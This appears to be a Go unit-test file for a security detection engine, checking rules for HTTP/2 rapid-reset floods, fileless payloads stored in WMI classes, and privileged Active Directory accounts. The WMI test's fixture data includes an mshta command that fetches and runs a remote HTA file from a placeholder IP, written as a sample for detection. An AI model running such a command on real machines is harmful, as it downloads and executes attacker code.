package detect

import (
	"strconv"
	"testing"
	"time"

	"tracefall/internal/model"
)

func TestWave16_HTTP2RapidResetDoS(t *testing.T) {
	ts := time.Date(2025, 3, 1, 12, 0, 0, 0, time.UTC)
	var evts []model.Event
	for i := 1; i <= 120; i++ {
		evts = append(evts, model.Event{
			ID:              "h2-" + strconv.Itoa(i),
			CaseID:          "case-1",
			Timestamp:       ts,
			EventType:       model.EventNetworkHTTP2,
			NetworkSource:   "198.51.100.25",
			NetworkDest:     "203.0.113.10",
			NetworkDestPort: 443,
			Extra: map[string]string{
				"http2_stream_id":        strconv.Itoa(i*2 - 1),
				"method":                 "GET",
				"authority":              "app.corp.example",
				"path":                   "/api/health",
				"server_header":          "nginx/1.24.0",
				"http2_reset":            "true",
				"http2_reset_error_code": "8",
				"http2_reset_error":      "CANCEL",
			},
		})
	}
	findings := (http2RapidResetDoSRule{}).Evaluate(evts)
	if len(findings) != 1 {
		t.Fatalf("got %d findings, want 1", len(findings))
	}
	if findings[0].Severity != model.SeverityHigh || findings[0].Confidence != model.ConfidenceHigh {
		t.Errorf("got sev=%s conf=%s, want high/high", findings[0].Severity, findings[0].Confidence)
	}

	// Normal HTTP/2 traffic without resets must produce zero findings.
	var benign []model.Event
	for i := 1; i <= 100; i++ {
		benign = append(benign, model.Event{
			ID:              "ok-" + strconv.Itoa(i),
			CaseID:          "case-1",
			Timestamp:       ts,
			EventType:       model.EventNetworkHTTP2,
			NetworkSource:   "198.51.100.30",
			NetworkDest:     "203.0.113.10",
			NetworkDestPort: 443,
			Extra: map[string]string{
				"method":      "GET",
				"authority":   "app.corp.example",
				"path":        "/index.html",
				"http2_reset": "false",
			},
		})
	}
	if got := (http2RapidResetDoSRule{}).Evaluate(benign); len(got) != 0 {
		t.Fatalf("benign HTTP/2 produced %d findings, want 0", len(got))
	}
}

func TestWave16_WMIFilelessClassStorage(t *testing.T) {
	evts := []model.Event{
		{
			ID:           "wmi-1",
			CaseID:       "case-1",
			EventType:    model.EventWMISnapshot,
			ArtifactType: model.ArtifactWMIRepository,
			CommandLine:  "cmd /c 'mshta http://198.51.100.44/sync.hta'",
			Extra: map[string]string{
				"wmi_class":            "ConfigBackupStore",
				"wmi_property_name":    "PayloadData",
				"wmi_payload_encoding": "base64_utf16le",
				"wmi_decoded_payload":  "cmd /c 'mshta http://198.51.100.44/sync.hta'",
				"wmi_fileless_storage": "true",
			},
		},
		{
			ID:           "wmi-2",
			CaseID:       "case-1",
			EventType:    model.EventWMISnapshot,
			ArtifactType: model.ArtifactWMIRepository,
			Extra: map[string]string{
				"wmi_class": "NTEventLogEventConsumer",
			},
		},
	}
	findings := (wmiFilelessClassStorageRule{}).Evaluate(evts)
	if len(findings) != 1 {
		t.Fatalf("got %d findings, want 1", len(findings))
	}
	if findings[0].Severity != model.SeverityHigh {
		t.Errorf("severity = %s, want high", findings[0].Severity)
	}
}

func TestWave16_NTDSPrivilegedAccountAnomaly(t *testing.T) {
	evts := []model.Event{
		{
			ID:        "ad-1",
			CaseID:    "case-1",
			EventType: model.EventADAccountRecord,
			User:      "jdoe",
			Extra: map[string]string{
				"sam_account_name":           "jdoe",
				"cn":                         "Jane Doe",
				"uac_raw":                    "0x00000200",
				"account_disabled":           "false",
				"is_computer":                "false",
				"ad_groups":                  "Administrators, Developers, Domain Users",
				"is_privileged_group_member": "true",
			},
		},
		{
			ID:        "ad-2",
			CaseID:    "case-1",
			EventType: model.EventADAccountRecord,
			User:      "Administrator",
			Extra: map[string]string{
				"sam_account_name":           "Administrator",
				"uac_raw":                    "0x00000200",
				"account_disabled":           "false",
				"is_computer":                "false",
				"ad_groups":                  "Administrators, Domain Admins",
				"is_privileged_group_member": "true",
			},
		},
	}
	findings := (ntdsPrivilegedAccountRule{}).Evaluate(evts)
	if len(findings) != 1 {
		t.Fatalf("got %d findings, want 1 (Administrator must be excluded)", len(findings))
	}
}
